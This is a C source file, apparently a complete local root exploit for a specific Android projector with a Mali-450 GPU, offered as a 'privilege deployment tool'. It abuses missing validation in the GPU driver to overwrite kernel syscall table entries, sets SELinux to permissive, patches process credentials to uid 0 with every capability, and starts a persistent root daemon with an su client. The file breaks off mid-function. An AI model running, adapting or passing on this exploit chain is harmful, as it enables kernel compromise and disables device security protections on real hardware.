/*
 * D2421 (Nebula Capsule II / DM8261, Amlogic S905X, Mali-450 Utgard r8p0,
 *        ARM32 Linux 4.9.113) -- privilege deployment tool
 *
 * Usage:
 *   amlutgard_su              deploy, then enter a root shell
 *   amlutgard_su -c <cmd...>  deploy, then run one command
 *   amlutgard_su --dry-run    calibrate + self-test only; writes nothing (safe)
 *   amlutgard_su --help       show help
 *
 * Core facts (all confirmed by offline disassembly of this firmware):
 *   mali_mem_validation_check @ mali.ko+0xFF84 == { mov r0,#0; return }
 *   PP job: 408 bytes copied word-by-word from userspace;
 *           job+168/172/176 -> PP regs 0x100/0x104/0x108
 *   ioctl: MEM_BIND=0xc0288302 PP_START_JOB=0xc1988400 WAIT_NOTIF=0xc0688202
 *          MEM_ALLOC=0xc0288300 GET_API=0xc0048203
 *   sys_call_table=0xC0308784 (.text: read-only to the CPU, writable by the GPU)
 *   the write window starts at slot 299 (0xC0308C30, 8-byte aligned) and covers 299..314
 *
 * Escalation path: prepare_creds() copies the current process's credentials
 * (including the session keyring); uid/gid/caps are patched in place and
 * committed with commit_creds(). The keyring is preserved, so FBE /data works.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/select.h>
#include <poll.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <termios.h>
#include <stddef.h>
#include <libgen.h>

#define MALI_IOC_MEM_BIND     0xc0288302u
#define MALI_IOC_PP_START_JOB 0xc1988400u
#define MALI_IOC_WAIT_NOTIF   0xc0688202u
#define ION_IOC_ALLOC         0xc0144900u
#define ION_IOC_SHARE         0xc0084904u

#define BIND_EXTERNAL         (1u << 11)
#define BIND_DMABUF           0x200u

/* ---- write-back configuration (verified on this SoC) ----
 * fmt=0x08 with encoder id 0 is the only configuration that emits an arbitrary
 * 32-bit constant flat across all 64 bytes. Every 32-byte format is either
 * dithered or a single-byte repeat, so neither can carry a kernel address. */
#define WB_FMT 0x08u
#define ENC_ID 0

/* ---- firmware constants (verified) ---- */
#define SLOT_PHYS_BASE        0x00308000u
#define SLOT_PHYS_OFFSET      0x00000C30u /* slot 299: 8-byte aligned (0xC30 & ~7 == 0xC30) */
#define ADDR_MEMSET           0xC06CF640u
#define ADDR_SYS_NI           0xC034BB24u
#define ADDR_PANIC_OOPS       0xC182A66Cu
#define ADDR_SELINUX          0xC18E3010u
#define HIJACK_NR             299

/* prepare_creds() copies current->cred verbatim (session keyring included and
 * refcounted), unlike prepare_kernel_cred() which zeroes cred+0x54..0x64. */
#define ADDR_PREPARE_CREDS    0xC034D2C8u
#define ADDR_COMMIT_CREDS     0xC034CED0u

/* struct cred offsets (verified against init_cred @0xC1719668) */
#define CRED_UID_GID_OFF      0x04
#define CRED_CAP_INH_OFF      0x28
#define CRED_CAP_PERM_OFF     0x30
#define CRED_CAP_AMB_OFF      0x48

struct mali_bind {
    uint64_t ctx;
    uint32_t vaddr, size, flags, pad;
    uint32_t word0, rights, extflags, pad2;
};
struct ion_alloc {
    uint32_t len, align, heap_mask, flags, handle;
};
struct ion_fd {
    uint32_t handle;
    int32_t fd;
};

static int mali_fd = -1, ion_fd = -1, cmd_fd = -1, cal_fd = -1;
static int slot_bound = 0; /* SLOT_VA bound to the kernel page in this mali ctx */
static uint32_t CMD_VA = 0x20000000u, EXT_VA = 0x40000000u, SLOT_VA = 0x41000000u;
static void *cmd_buf     = NULL;
static uint8_t *cal_pg   = NULL;
static uint32_t ion_mask = 1u;

/* Last-resort reporting: print the signal and faulting address, then exit. Keep
 * it async-signal-safe - only write(2) and _exit(3) are used. */
static void crash_handler(int sig, siginfo_t *si, void *uc) {
    (void)uc;
    char b[256];
    int n = snprintf(b, sizeof b, "[CRASH] sig=%d fault_addr=%p\n", sig, si ? si->si_addr : 0);
    if (n > 0)
        write(2, b, n);
    _exit(139);
}
/* Catch the faults this tool can plausibly take (bad address from a misfiring
 * write, undefined instruction from a wrong kernel address). */
static void install_crash_handler(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = crash_handler;
    sa.sa_flags     = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, 0);
    sigaction(SIGBUS, &sa, 0);
    sigaction(SIGILL, &sa, 0);
}

/* Raw ARM EABI syscall. All argument registers are hard-bound so the compiler
 * can never leave r1/r2/r3 holding stale values across the svc. */
static inline long rawsys4(long nr, long a, long b, long c, long d) {
    register long r0 __asm__("r0") = a;
    register long r1 __asm__("r1") = b;
    register long r2 __asm__("r2") = c;
    register long r3 __asm__("r3") = d;
    register long r7 __asm__("r7") = nr;
    __asm__ volatile("svc #0" : "+r"(r0), "+r"(r1), "+r"(r2), "+r"(r3) : "r"(r7) : "memory", "cc");
    return r0;
}
/* Invoke the hijacked syscall slot (299) with three arguments. */
#define hijacked_syscall(a, b, c) rawsys4(HIJACK_NR, (long)(a), (long)(b), (long)(c), 0)

/* Field writers for the flat PP job descriptor handed to the driver. The
 * offsets are the driver's ABI, not a structure we can include. */
static void put32(void *b, unsigned o, uint32_t v) {
    *(uint32_t *)((char *)b + o) = v;
}
/* 64-bit variant; job+8 (job id) and job+400 (completion word) are u64. */
static void put64(void *b, unsigned o, uint64_t v) {
    *(uint64_t *)((char *)b + o) = v;
}
/* Byte-swap used by encoder() variants 3..5. */
static uint32_t bswap32(uint32_t x) {
    return (x >> 24) | ((x >> 8) & 0xff00u) | ((x << 8) & 0xff0000u) | (x << 24);
}

/* Program the minimal PP command stream: one write-back burst of 0x400 bytes.
 * cmd_buf must already be bound at CMD_VA. */
static void build_shader(void) {
    uint32_t *c = (uint32_t *)cmd_buf;
    memset(cmd_buf, 0, 0x4000);
    c[0] = 0;
    c[1] = 0xB8000000u;
    c[2] = 0xE0000002u | (((CMD_VA + 0x3000u) >> 3) & ~0xE0000003u);
    c[3] = 0xB0000000u;
    c[4] = 0;
    c[5] = 0xBC000000u;
    c[6] = 0;
    c[7] = 0;
}
/* Attach a GPU virtual range. BIND_DMABUF takes a dma-buf fd in word0,
 * BIND_EXTERNAL takes a physical address - the latter is what makes this whole
 * technique possible on a device whose driver drops its validation. */
static int bind_region(uint32_t va, uint32_t size, uint32_t flags, uint32_t w0) {
    struct mali_bind b;
    memset(&b, 0, sizeof b);
    b.vaddr = va;
    b.size  = size;
    b.flags = flags;
    b.word0 = w0;
    return ioctl(mali_fd, MALI_IOC_MEM_BIND, &b);
}
/* Submit one PP write-back job and wait for it.
 *
 * dest is the GPU virtual address to write to; c0/c1 are the two 32-bit halves
 * the write-back unit expands into WB_FMT pixels across 64 bytes.
 * Returns 0 once the job has completed (WAIT_NOTIF blocks until then), -1 if
 * submission failed, -2 if the notification failed. A silently dropped job is
 * indistinguishable from a successful one here - that is why every caller
 * verifies the effect instead of trusting this return value. */
static int pp_wb_raw(uint32_t dest, uint32_t c0, uint32_t c1) {
    static volatile uint32_t done;
    uint8_t job[408];
    memset(job, 0, sizeof job);
    done = 0;
    put64(job, 8, 0x7777);
    put32(job, 20, CMD_VA);
    put32(job, 24, CMD_VA + 0x1000);
    put32(job, 32, 0x02);
    put32(job, 44, c0);
    put32(job, 48, c1);
    put32(job, 52, c0);
    put32(job, 56, c1);
    put32(job, 68, CMD_VA + 0x2000);
    put32(job, 72, (0x400u << 16) | 0x400u);
    put32(job, 84, 1);
    put32(job, 88, 1);
    put32(job, 92, 0x77);
    put32(job, 96, 1);
    put32(job, 104, 0xE0C);
    put32(job, 108, 0x8888);
    put32(job, 168, 0x02);
    put32(job, 172, dest);
    put32(job, 176, WB_FMT);
    put32(job, 188, 0);
    put32(job, 200, 0);
    put32(job, 328, 1);
    put32(job, 352, 0);
    put32(job, 396, (uint32_t)-1);
    put64(job, 400, (uint64_t)(uintptr_t)&done);
    if (ioctl(mali_fd, MALI_IOC_PP_START_JOB, job) < 0)
        return -1;
    uint8_t notif[104];
    memset(notif, 0, sizeof notif);
    if (ioctl(mali_fd, MALI_IOC_WAIT_NOTIF, notif) < 0)
        return -2;
    /* NOTE: `done` is handed to the kernel at job+400, but this driver does not
     * appear to write it (the reference implementation never reads it either).
     * Job completion is instead inferred from WAIT_NOTIF returning plus the
     * caller's own verification of the written page, so a dropped job shows up
     * as "verification failed" and gets retried - not as a false success here. */
    return 0;
}
/*
 * Evict the CPU cache line that holds sys_call_table[299..314].
 *
 * The GPU writes memory through DMA, which does not snoop the CPU caches, so a
 * freshly written table entry stays invisible until its line is evicted. Walking
 * a buffer larger than the CPU's caches forces that eviction.
 *
 * Sized for this SoC (Cortex-A53): L1D 32 KB, L2 512 KB per core. 2 MB is 4x L2,
 * which is ample - the previous 48 MB was ~96x more than needed and cost 132 ms
 * per call on hardware.
 */
static char *thrash_buf = NULL;
static size_t thrash_len = 0;

/* Allocate the eviction buffer once. Returns its length, or 0 on failure so the
 * caller can surface the problem instead of silently continuing without an
 * eviction (which would leave the CPU reading a stale table entry). */
static size_t cache_buf_prepare(void) {
    const size_t n = 2u << 20; /* 4x the 512 KB L2 of this Cortex-A53 */
    if (!thrash_buf) {
        thrash_buf = malloc(n);
        if (!thrash_buf)
            return 0;
        memset(thrash_buf, 1, n);
        thrash_len = n;
    }
    return thrash_len;
}

/* Evict the cache line holding the syscall table entry so the CPU picks up what
 * the GPU wrote. Only touches our own buffer; the table itself is not read. */
static void cache_thrash(void) {
    size_t n = cache_buf_prepare();
    if (!n)
        return;
    volatile char *p = thrash_buf;
    for (size_t i = 0; i < n; i += 32)
        p[i] = (char)(i * 7);
    for (size_t i = 0; i < n; i += 32)
        (void)p[i];
}
/* Allocate from ION and return a dma-buf fd. The heap id differs between
 * kernels, so the caller tries several masks. */
static int ion_open_page(uint32_t mask, uint32_t len, int *outfd) {
    struct ion_alloc a;
    memset(&a, 0, sizeof a);
    a.len       = len;
    a.align     = 0x1000;
    a.heap_mask = mask;
    if (ioctl(ion_fd, ION_IOC_ALLOC, &a) < 0)
        return -1;
    struct ion_fd f;
    f.handle = a.handle;
    f.fd     = -1;
    if (ioctl(ion_fd, ION_IOC_SHARE, &f) < 0)
        return -2;
    *outfd = f.fd;
    return 0;
}
/* Open /dev/mali and /dev/ion, allocate and bind the command + calibration
 * buffers. Safe to call after gpu_teardown(). */
static int setup_gpu_quiet = 0;
/* Bring the GPU driver up: open both device nodes, allocate and mmap the command
 * and calibration buffers, then publish them with MEM_BIND.
 *
 * Every failure path shares one exit. A failed attempt is retried by
 * gpu_init_and_verify(), which calls gpu_teardown() first, so nothing has to be
 * unwound here - the partial state is exactly what teardown() expects. */
static int setup_gpu(void) {
    mali_fd = open("/dev/mali", O_RDWR);
    if (mali_fd < 0)
        mali_fd = open("/dev/mali0", O_RDWR);
    ion_fd = open("/dev/ion", O_RDWR);
    if (mali_fd < 0 || ion_fd < 0) {
        if (!setup_gpu_quiet)
            printf("[-] open /dev/mali errno=%d, /dev/ion errno=%d\n", errno, errno);
        return -1;
    }
    uint32_t masks[] = {1u, 1u << 2, 1u << 1, 0xffffffffu};
    int r            = -1;
    for (int i = 0; i < 4; i++) {
        r = ion_open_page(masks[i], 0x4000, &cmd_fd);
        if (r == 0) {
            ion_mask = masks[i];
            break;
        }
    }
    if (r != 0) {
        printf("[-] ion ALLOC failed (r=%d errno=%d)\n", r, errno);
        return -1;
    }
    cmd_buf = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_SHARED, cmd_fd, 0);
    if (cmd_buf == MAP_FAILED) {
        printf("[-] ion cmd mmap errno=%d\n", errno);
        return -1;
    }
    if ((uintptr_t)cmd_buf < 0x100000) {
        printf("[-] ion mmap=%p (0x400008 BUG) - ion_mmap broken\n", cmd_buf);
        return -1;
    }
    if (bind_region(CMD_VA, 0x4000, BIND_DMABUF, (uint32_t)cmd_fd) < 0) {
        printf("[-] bind cmd errno=%d\n", errno);
        return -1;
    }
    build_shader();
    if (ion_open_page(ion_mask, 0x1000, &cal_fd) != 0) {
        printf("[-] ion calib alloc fail\n");
        return -1;
    }
    cal_pg = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, cal_fd, 0);
    if (cal_pg == MAP_FAILED || (uintptr_t)cal_pg < 0x100000) {
        printf("[-] ion calib mmap bad\n");
        return -1;
    }
    if (bind_region(EXT_VA, 0x1000, BIND_DMABUF, (uint32_t)cal_fd) < 0) {
        printf("[-] bind calib errno=%d\n", errno);
        return -1;
    }
    return 0;
}
/* Release every GPU handle so the next setup_gpu() gets a fresh context. */
static void gpu_teardown(void) {
    /* The slot bind lives in the mali fd we are about to close, so it must be
     * re-established on the next setup_gpu(). */
    slot_bound = 0;
    if (cmd_buf && cmd_buf != MAP_FAILED)
        munmap(cmd_buf, 0x4000);
    if (cal_pg && cal_pg != MAP_FAILED)
        munmap(cal_pg, 0x1000);
    cmd_buf = NULL;
    cal_pg  = NULL;
    if (cmd_fd >= 0) {
        close(cmd_fd);
        cmd_fd = -1;
    }
    if (cal_fd >= 0) {
        close(cal_fd);
        cal_fd = -1;
    }
    if (ion_fd >= 0) {
        close(ion_fd);
        ion_fd = -1;
    }
    if (mali_fd >= 0) {
        close(mali_fd);
        mali_fd = -1;
    }
}

/* encoder: produce (c0,c1) that make the write-back emit V. */
static int encoder(int id, uint32_t V, uint32_t *c0, uint32_t *c1) {
    switch (id) {
    case 0:
        *c0 = V;
        *c1 = V;
        return 0;
    case 1:
        *c0 = V;
        *c1 = 0;
        return 0;
    case 2:
        *c0 = 0;
        *c1 = V;
        return 0;
    case 3:
        *c0 = bswap32(V);
        *c1 = bswap32(V);
        return 0;
    case 4:
        *c0 = bswap32(V);
        *c1 = 0;
        return 0;
    case 5:
        *c0 = 0;
        *c1 = bswap32(V);
        return 0;
    case 6: {
        uint32_t b0 = V & 0xff, b1 = (V >> 8) & 0xff, b2 = (V >> 16) & 0xff, b3 = (V >> 24) & 0xff;
        *c0 = (b2 << 16) | (b3 << 24);
        *c1 = b0 | (b1 << 8);
        return 0;
    }
    }
    return -1;
}

/* Submit one write of V into the private calibration page at 0x800 and report
 * whether it landed exactly there, flat, for the full 64 bytes.
 *
 * Only "changed" and "all_eq" are returned: the landing offset is checked here
 * and a mismatch is a hard failure, so the caller never needs the raw numbers.
 * Returns 0 on a good sample, negative on a dropped or misplaced write. */
static int calib_try(uint32_t V, int *changed_out, int *all_eq_out) {
    uint32_t c0, c1;
    if (encoder(ENC_ID, V, &c0, &c1) != 0)
        return -1;
    const uint32_t off = 0x800;
    memset(cal_pg, 0xA5, 0x1000);
    if (pp_wb_raw(EXT_VA + off, c0, c1) != 0)
        return -2;
    int first = -1, changed = 0;
    for (uint32_t i = 0; i < 0x1000; i++)
        if (cal_pg[i] != 0xA5) {
            if (first < 0)
                first = i;
            changed++;
        }
    if (first != (int)off)
        return -3;
    int ndw = changed / 4, all_eq = 1;
    for (int d = 0; d < ndw; d++) {
        uint32_t w;
        memcpy(&w, cal_pg + off + d * 4, 4);
        if (w != V) {
            all_eq = 0;
            break;
        }
    }
    *changed_out = changed;
    *all_eq_out  = all_eq;
    return 0;
}

/*
 * Verify that fmt=0x08 / enc=0 writes V flat across 64 bytes. This is the only
 * arbitrary-value write-back configuration on this hardware (32B formats are
 * dithered or single-byte repeats and cannot carry a 32-bit address).
 *
 * GPU job submission is occasionally LOST silently, so retry generously and
 * accept "at least one good sample".
 */
/* Confirm the GPU can write WB_FMT flat for 64 bytes. The format is a hardware
 * constant on this SoC, so nothing is handed back: true/false is the whole
 * answer, and the caller uses WB_FMT directly. */
static int calibrate(uint32_t V) {
    for (int t = 0; t < 20; t++) {
        int changed, all_eq;
        if (calib_try(V, &changed, &all_eq) != 0)
            continue;
        if (changed == 64 && all_eq)
            return 1;
    }
    return 0;
}

/*
 * Write one constant into sys_call_table[299..314].
 *
 * `tries` exists because the GPU occasionally drops a submitted job silently.
 * Callers that verify the effect themselves (stage 1/2/3) pass 1; the two
 * stages with no external verification (commit_creds, restore) pass 3 so a
 * dropped job still gets further chances.
 *
 * pp_wb_raw() blocks in WAIT_NOTIF until the job has completed, so no extra
 * settling delay is needed after it: the write is already in memory when it
 * returns. cache_thrash() is still required - it evicts the (hot) cache line
 * holding the table entry so the next syscall observes the new value.
 */
static int write_slots(uint32_t W, int tries) {
    uint32_t c0, c1;
    if (encoder(ENC_ID, W, &c0, &c1) != 0)
        return -1;
    if (!slot_bound) {
        if (bind_region(SLOT_VA, 0x1000, BIND_EXTERNAL, SLOT_PHYS_BASE) < 0) {
            printf("[-] bind slot page errno=%d\n", errno);
            return -1;
        }
        slot_bound = 1;
    }
    int ok = 0;
    for (int t = 0; t < tries; t++) {
        if (pp_wb_raw(SLOT_VA + SLOT_PHYS_OFFSET, c0, c1) == 0) {
            cache_thrash();
            ok = 1;
        }
    }
    return ok ? 0 : -1;
}

/* Verify the external-bind write lands exactly at the requested offset (the
 * crash that hit slot 297 proves a +-4 shift is possible). Done on a scratch
 * offset of the private page, never on the live table. */
static int selftest_offset(void) {
    const uint32_t off2 = 0x640;
    uint32_t c0, c1;
    encoder(ENC_ID, 0xDEADBEEFu, &c0, &c1);
    for (int t = 0; t < 20; t++) {
        memset(cal_pg, 0x5A, 0x1000);
        if (pp_wb_raw(EXT_VA + off2, c0, c1) != 0)
            continue;
        int first = -1, ch = 0;
        for (uint32_t i = 0; i < 0x1000; i++)
            if (cal_pg[i] != 0x5A) {
                if (first < 0)
                    first = i;
                ch++;
            }
        if (first != (int)off2 || ch != 64)
            continue;
        uint32_t w;
        memcpy(&w, cal_pg + off2, 4);
        if (w != 0xDEADBEEFu)
            continue;
        printf("[+] self-test passed: write landed exactly at offset (attempt %d)\n", t + 1);
        return 0;
    }
    printf("[-] selftest failed after retries\n");
    return -2;
}

/* read /sys/fs/selinux/enforce (shell-readable; valid once permissive) */
static int read_enforce(void) {
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    if (!f)
        return -1;
    int v = -1;
    if (fscanf(f, "%d", &v) != 1)
        v = -1;
    fclose(f);
    return v;
}

/* Prove slot 299 really is memset with a non-destructive toggle of
 * selinux_enforcing: memset writes 0x10 over it (non-zero), memmove is a no-op,
 * sys_ni returns -ENOSYS. Only memset changes the observable. */
static int verify_slot_is_memset(void) {
    const unsigned ea = ADDR_SELINUX;
    hijacked_syscall(ea, ea, 4u);
    int v = read_enforce();
    hijacked_syscall(ADDR_SELINUX, 0, 4);
    int v2 = read_enforce();
    return (v != 0 && v2 == 0);
}

/*
 * Bring the GPU up and verify the write-back path, retrying with a FULL device
 * re-open.
 *
 * Observed on this hardware: the first batch of PP jobs submitted by a freshly
 * started process (most reliably right after boot) is sometimes dropped in its
 * entirety -- a probe then reports NONE at every offset, i.e. all 31 writes in
 * that process vanish. A second process started immediately afterwards succeeds
 * every time. Tearing the context down and re-opening /dev/mali reproduces the
 * "second process" state, so this recovers deterministically instead of asking
 * the user to run the tool twice.
 */
static int gpu_init_and_verify(void) {
    for (int attempt = 0; attempt < 6; attempt++) {
        gpu_teardown();
        slot_bound      = 0;
        setup_gpu_quiet = (attempt > 0);
        int sr          = setup_gpu();
        setup_gpu_quiet = 0;
        if (sr != 0) {
            usleep(150000);
            continue;
        }
        if (attempt > 0)
            printf("[*] gpu retry %d/6\n", attempt);
        if (calibrate(ADDR_MEMSET))
            return 0;
        if (attempt == 0)
            printf("[*] GPU not ready yet; re-initialising...\n");
        usleep(120000);
    }
    return -1;
}

/* Encoder self-check: prove a write of ADDR_MEMSET through the PP engine
 * really lands on a page we own, before touching the live syscall table. */
static int verify_write_primitive(void) {
    unsigned char *p = cal_pg;
    uint32_t w;
    uint32_t c0, c1;
    encoder(ENC_ID, ADDR_MEMSET, &c0, &c1);
    memset(p, 0xA5, 0x1000);
    pp_wb_raw(EXT_VA + 0x800, c0, c1);
    memcpy(&w, p + 0x800, 4);
    if (w != ADDR_MEMSET) {
        printf("[-] encoder self-check failed (got 0x%08x). abort.\n", w);
        return 1;
    }
    if (selftest_offset() != 0) {
        printf("[-] offset selftest failed; refusing to write the table. abort.\n");
        return 1;
    }
    return 0;
}

/* Stage 1: hijack sys_call_table[299..314] -> memset, prove the window really
 * landed via the SELinux toggle, then turn SELinux permissive and clear
 * panic_on_oops. On failure nothing is written and the caller can just abort. */
static int stage1_hijack_table(void) {
    int landed = 0;
    for (int t = 0; t < 10 && !landed; t++) {
        if (write_slots(ADDR_MEMSET, 1) != 0) {
            usleep(20000);
            continue;
        }
        landed = verify_slot_is_memset();
        if (!landed)
            usleep(30000);
    }
    if (!landed) {
        printf("[-] hijack not effective (harmless). Abort.\n");
        /* Never leave the table pointing at memset: a partial write followed by
         * a failed verification is unlikely but would turn slot 299 into a wild
         * write for every process. */
        write_slots(ADDR_SYS_NI, 3);
        return 1;
    }
    hijacked_syscall(ADDR_SELINUX, 0, 4);
    printf("[+] stage1: insert memset to syscall table, SELinux set to permissive\n");
    hijacked_syscall(ADDR_PANIC_OOPS, 0, 4);
    return 0;
}

/* Stage 2: copy our own credential through prepare_creds(). This verbatim copy
 * keeps the session keyring chain (cred+0x54), which is what makes FBE /data
 * writable afterwards. Returns the new cred pointer via *cred_out. */
static int stage2_snapshot_cred(unsigned long *cred_out) {
    unsigned long cred = 0;
    for (int t = 0; t < 8 && !cred; t++) {
        write_slots(ADDR_PREPARE_CREDS, 1);
        unsigned long r = (unsigned long)rawsys4(HIJACK_NR, 0, 0, 0, 0);
        /* kernel pointers live in [0xC0000000, 0xFFFF0000); errors are 0xFFFFFFxx */
        if (r >= 0xC0000000UL && r < 0xFFFF0000UL)
            cred = r;
        else
            usleep(20000);
    }
    if (!cred) {
        printf("[-] prepare_creds() did not return a cred\n");
        write_slots(ADDR_SYS_NI, 1);
        return 1;
    }
    printf("[+] stage2: root credential template is obtained\n");
    *cred_out = cred;
    return 0;
}

/* Stage 3: switch the window back to memset, re-prove it landed, then patch the
 * credential copy: uid/gid -> 0 and every capability on. Nothing takes effect
 * yet - the copy is only committed in stage 4.
 *
 * The landing check is fail-safe: with n=0 both memset(dst,0,0) and
 * prepare_creds() return without dereferencing dst, and only memset echoes dst
 * back, so we can tell which function currently occupies slot 299. */
static int stage3_patch_cred(unsigned long cred) {
    int ml = 0;
    for (int t = 0; t < 12 && !ml; t++) {
        write_slots(ADDR_MEMSET, 1);
        unsigned long dst = 0x11110000UL;
        if ((unsigned long)rawsys4(HIJACK_NR, (long)dst, 0, 0, 0) == dst)
            ml = 1;
        else
            usleep(20000);
    }
    if (!ml) {
        printf("[-] memset window did not land; refusing to patch\n");
        write_slots(ADDR_SYS_NI, 1);
        return 1;
    }
    hijacked_syscall(cred + CRED_UID_GID_OFF, 0x00, 0x24);  /* uid..fsgid, securebits = 0 */
    hijacked_syscall(cred + CRED_CAP_INH_OFF, 0x00, 0x08);  /* cap_inheritable = 0 */
    hijacked_syscall(cred + CRED_CAP_PERM_OFF, 0xFF, 0x18); /* permitted/effective/bset = all */
    hijacked_syscall(cred + CRED_CAP_AMB_OFF, 0x00, 0x08);  /* cap_ambient = 0 */
    printf("[+] stage3: template now rooted, activation pending\n");
    return 0;
}

/* Stage 4: commit the patched credential onto this thread. The resulting
 * uid/euid are reported (and handed back) so the caller can verify. */
static void stage4_commit_cred(unsigned long cred,
                               unsigned long *ruid_out, unsigned long *reuid_out) {
    write_slots(ADDR_COMMIT_CREDS, 3);
    rawsys4(HIJACK_NR, (long)cred, 0, 0, 0);

    unsigned long ruid  = (unsigned long)rawsys4(__NR_getuid, 0, 0, 0, 0);
    unsigned long reuid = (unsigned long)rawsys4(__NR_geteuid, 0, 0, 0, 0);
    printf("[+] stage4: elevated, now running as uid=%lu euid=%lu\n", ruid, reuid);
    *ruid_out  = ruid;
    *reuid_out = reuid;
}

/* Stage 5: restore the window to sys_ni. Always runs, whether or not the commit
 * took effect, so the table is never left pointing at memset. */
static void stage5_restore_table(void) {
    write_slots(ADDR_SYS_NI, 3);
    (void)rawsys4(HIJACK_NR, 0, 0, 0, 0); /* probe: confirm table responds */
    printf("[+] stage5: syscall table restored\n");
}

/* Live FBE check: create, write and delete a 3-byte file under /data. Succeeds
 * only if the session keyring survived the credential swap. */
static void verify_data_partition(void) {
    int fd = open("/data/local/tmp/.amlutgard_su_root_test", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        ssize_t w = write(fd, "ok\n", 3);
        close(fd);
        unlink("/data/local/tmp/.amlutgard_su_root_test");
        printf("[+] /data partition write: %s.\n", (w == 3) ? "PASSED" : "FAILED");
    } else {
        printf("[-] /data partition write: open failed errno=%d (%s)\n", errno, strerror(errno));
    }
}

/* Full chain. Each stage is a separate function so the sequence reads top to
 * bottom; all failure paths leave the syscall table pointing at sys_ni. */
static int do_exploit(int go) {
    if (gpu_init_and_verify() != 0) {
        printf("[-] GPU write-back unavailable after retries; nothing was touched.\n");
        return 1;
    }
    if (verify_write_primitive() != 0)
        return 1;
    if (!go) {
        printf("[+] dry-run ok (encoder+offset verified, nothing written).\n");
        return 0;
    }

    if (stage1_hijack_table() != 0)
        return 1;

    unsigned long cred = 0;
    if (stage2_snapshot_cred(&cred) != 0)
        return 1;

    if (stage3_patch_cred(cred) != 0)
        return 1;

    unsigned long ruid = 0, reuid = 0;
    stage4_commit_cred(cred, &ruid, &reuid);

    stage5_restore_table();

    if (ruid != 0 || reuid != 0) {
        printf("[-] escalation did not take (uid still %lu)\n", ruid);
        return 1;
    }

    verify_data_partition();
    return 0;
}

/* ===========================================================================
 *  Persistent root service + non-setuid su client
 * ===========================================================================
 *
 * Why this design
 * ---------------
 * /data is mounted nosuid, so a classic setuid-root binary cannot work here.
 * Instead the exploiting process - which is already uid 0 - forks a detached
 * daemon that keeps that credential (and therefore the FBE session keyring)
 * and listens on an abstract unix socket. /data/local/tmp/su is an ordinary
 * 0755 executable that simply forwards the request to the daemon.
 *
 * Nothing outside /data/local/tmp is written, so no AVB-verified partition is
 * modified. The daemon dies with the boot, and one `amlutgard_su` run brings it back.
 */

#define SU_SOCK    "amlutgard_su_v1"       /* abstract namespace (leading NUL) */
#define SU_OP_STOP 0xFFFFFFFFu             /* cmdlen sentinel: shut the daemon down */
#define SU_OP_RAW  0xFFFFFFFEu             /* cmdlen sentinel: non-tty raw session */
/* The single staging location for the su client. It is bind-mounted over /sbin
 * (the first entry of the default $PATH), so one copy is enough - there is no
 * need to scatter more copies around /data. See su_mount_over_sbin(). */
#define SU_CLIENT  "/data/local/tmp/.su_sbin/su"
/* Version banner.  Keep a MAGISKSU-ish prefix because several widely used root
 * libraries sniff the output of `su -v` / `su --version` to decide whether a
 * usable su is present. */
#define SU_VER_SHORT "17.0:AMLUTGARD\n"
#define SU_VER_LONG  "amlutgard-su 1.0 (amlutgard_su_v1)\n"

/* frame types */
#define FR_DATA 1
#define FR_EXIT 2

/* Loop write(2) until everything is out, retrying on EINTR. */
static int write_full(int fd, const void *buf, size_t n) {
    const char *p = buf;
    while (n) {
        ssize_t w = write(fd, p, n);
        if (w <= 0) {
            if (w < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += w;
        n -= (size_t)w;
    }
    return 0;
}
/* Loop read(2) until exactly n bytes have arrived.
 * Returns -1 on EOF or error - a short read is never treated as success. */
static int read_full(int fd, void *buf, size_t n) {
    char *p = buf;
    while (n) {
        ssize_t r = read(fd, p, n);
        if (r <= 0) {
            if (r < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += r;
        n -= (size_t)r;
    }
    return 0;
}

/* Build the abstract-namespace address. sun_path[0] is NUL, so the name lives
 * only in the kernel and never touches the filesystem. */
static int sock_addr(struct sockaddr_un *sa) {
    memset(sa, 0, sizeof *sa);
    sa->sun_family = AF_UNIX;
    /* abstract socket: sun_path[0] == '\0', name follows */
    size_t n = strlen(SU_SOCK);
    memcpy(sa->sun_path + 1, SU_SOCK, n);
    return (int)(offsetof(struct sockaddr_un, sun_path) + 1 + n);
}

/* ---- server side ------------------------------------------------------- */

static void su_send_frame(int fd, unsigned char type, const void *data, uint32_t len) {
    unsigned char hdr[5];
    hdr[0] = type;
    memcpy(hdr + 1, &len, 4);
    if (write_full(fd, hdr, 5) != 0)
        return;
    if (len)
        write_full(fd, data, len);
}

/* Pump child output into frames until EOF, then report the exit status. */
static void su_pump_and_status(int src, int cfd, pid_t child) {
    char buf[4096];
    for (;;) {
        ssize_t r = read(src, buf, sizeof buf);
        if (r <= 0) {
            if (r < 0 && errno == EINTR)
                continue;
            break;
        }
        su_send_frame(cfd, FR_DATA, buf, (uint32_t)r);
    }
    int st = 0;
    waitpid(child, &st, 0);
    int code = WIFEXITED(st) ? WEXITSTATUS(st) : 128 + (WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    uint32_t u = (uint32_t)code;
    su_send_frame(cfd, FR_EXIT, &u, 4);
}

/* Run `sh -c cmd` as root and stream its combined output back as frames,
 * followed by the exit status. */
static void su_run_command(int cfd, char *cmd) {
    int p[2];
    if (pipe(p) != 0) {
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }
    pid_t q = fork();
    if (q == 0) {
        close(p[0]);
        close(cfd);
        dup2(p[1], 1);
        dup2(p[1], 2);
        if (p[1] > 2)
            close(p[1]);
        setenv("PATH", "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin", 1);
        setenv("HOME", "/data/local/tmp", 1);
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)0);
        _exit(127);
    }
    close(p[1]);
    if (q < 0) {
        close(p[0]);
        uint32_t u = 127;
